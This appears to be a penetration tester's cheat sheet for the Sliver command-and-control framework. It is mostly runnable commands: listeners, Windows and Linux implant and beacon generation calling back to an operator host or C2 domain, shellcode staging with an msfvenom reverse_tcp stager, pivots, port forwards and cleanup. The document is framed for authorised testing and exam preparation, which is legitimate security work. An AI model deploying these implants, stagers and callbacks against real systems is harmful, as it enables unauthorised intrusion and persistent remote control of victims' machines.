# Sliver

- [ ] Not on the OSCP exam: Sliver is kept out as a safe reading; OffSec names Empire and Covenant as allowed C2 frameworks but does not name Sliver

## Start the server
At the pwn-broker prompt: tool install sliver. Then run the server console on Kali:
sliver-server
- [ ] One tester needs no multiplayer listener or separate client: work in this console
- [ ] Obfuscated builds need about 8 GB of RAM; --skip-symbols trades that protection for a smaller, faster build
- [ ] Current reference: Sliver v1.7.9, https://sliver.sh/docs/?name=Getting+Started

## A separate operator, only when needed
In the server console:
multiplayer
new-operator --name <Username> --lhost <LHOST> --permissions all
operators
Copy the printed operator config to the client machine, then:
sliver-client import THE-OPERATOR-CONFIG
sliver-client
- [ ] The multiplayer listener must be running before the client connects; keep its TCP/31337 port private to the operators
- [ ] The server console owns new-operator and multiplayer; they are not client commands

## Listeners
Inside the Sliver console, one listener per callback protocol:
mtls --lhost 0.0.0.0 --lport 8888
https --lhost 0.0.0.0 --lport <LPORT> --domain <C2Domain>
dns --domains <C2Domain> --lhost 0.0.0.0 --lport 53
jobs
- [ ] HTTPS makes its own certificate when --cert and --key are absent; supply both PEM files to use my own
- [ ] DNS needs an authoritative NS delegation for <C2Domain> to this server and UDP/53 reachable; it is not DNS poisoning
- [ ] An implant's --http endpoint tries HTTPS first, then HTTP; use the https listener for HTTPS
- [ ] Keep --disable-otp off unless a documented interoperability need outweighs its one-time-password protection

## Generate implants
Windows and Linux interactive sessions, saved in the current directory:
generate --os windows --arch amd64 --mtls <LHOST>:8888 --save .
generate --os linux --arch amd64 --mtls <LHOST>:8888 --save .
Windows and Linux beacons, checking in every 30 seconds with up to five seconds of jitter:
generate beacon --os windows --arch amd64 --mtls <LHOST>:8888 --seconds 30 --jitter 5 --save .
generate beacon --os linux --arch amd64 --mtls <LHOST>:8888 --seconds 30 --jitter 5 --save .
An HTTPS session and a DNS beacon instead:
generate --os windows --arch amd64 --http <C2Domain>:<LPORT> --save .
generate beacon --os linux --arch amd64 --dns <C2Domain> --seconds 30 --jitter 5 --save .
- [ ] generate --help and generate beacon --help show every format and limit; generate info checks this server's cross-compilers
- [ ] implants lists builds and their generated names; regenerate --save . THE-IMPLANT-NAME writes one out again
- [ ] --debug only while diagnosing a failed callback; its output can disclose operation details

## Sessions and beacons
sessions
beacons
use THE-SESSION-OR-BEACON-ID
- [ ] A session is real time; background leaves it running
- [ ] A beacon queues tasks FIFO and returns them at check-in; tasks lists them and tasks fetch retrieves prior output
- [ ] From a beacon, interactive opens a session over a protocol compiled into that implant; close ends that session without killing the beacon
- [ ] shell and portfwd need an interactive session, not a beacon's queued task

## Staging
A reusable Windows shellcode profile and a TCP staging listener:
profiles new --os windows --arch amd64 --mtls <LHOST>:8888 --format shellcode win-shellcode
stage-listener --url tcp://<LHOST>:8080 --profile win-shellcode --prepend-size
A Metasploit custom stager for that listener, with no Meterpreter payload:
msfvenom -p windows/x64/custom/reverse_tcp LHOST=<LHOST> LPORT=8080 -f raw -o stager.bin
- [ ] LHOST and LPORT are the staging listener, not the implant's mTLS listener
- [ ] Sliver's generate stager command is removed; use msfvenom or a custom stager
- [ ] v1.7.9's stage-listener source accepts only tcp despite older HTTP examples; this listener always sends the stage size first
- [ ] The staging listener is a separate job; keep the mTLS listener up too

## Pivots and port forwards
From an interactive session, a TCP pivot listener on that session's host:
pivots tcp --bind 0.0.0.0 --lport 9898
pivots
From the main console, an implant whose C2 goes through that listener:
generate --os windows --arch amd64 --tcp-pivot <PivotInternalIP>:9898 --save .
- [ ] Pivots chain Sliver C2 traffic only, need session mode, and work only between implants from the same server
- [ ] A named-pipe alternative on Windows: pivots named-pipe --bind THE-PIPE-NAME, then generate --named-pipe <PivotInternalIP>/pipe/THE-PIPE-NAME
From the original interactive session, forward a local port to a host beyond it:
portfwd add --bind 127.0.0.1:8080 --remote <InternalIP>:<Port>
portfwd
- [ ] This is generic TCP over the existing C2, not a pivot listener; the service is then on 127.0.0.1:8080 on this client

## Cleanup
Remove forwards and pivot listeners from their interactive session first:
portfwd rm --id THE-FORWARD-ID
pivots stop --id THE-PIVOT-ID
From the main console, terminate implants, listeners and records after their evidence is saved:
background
sessions -k THE-SESSION-ID
beacons -k THE-BEACON-ID
jobs
jobs -k THE-JOB-ID
jobs -K
implants rm THE-IMPLANT-NAME
profiles rm win-shellcode
exit
Delete local payloads and operator configs that are not needed for the report:
rm -f THE-IMPLANT-FILE THE-STAGER-FILE THE-OPERATOR-CONFIG
- [ ] Remove target-side payloads and persistence separately; killing a listener does not remove either
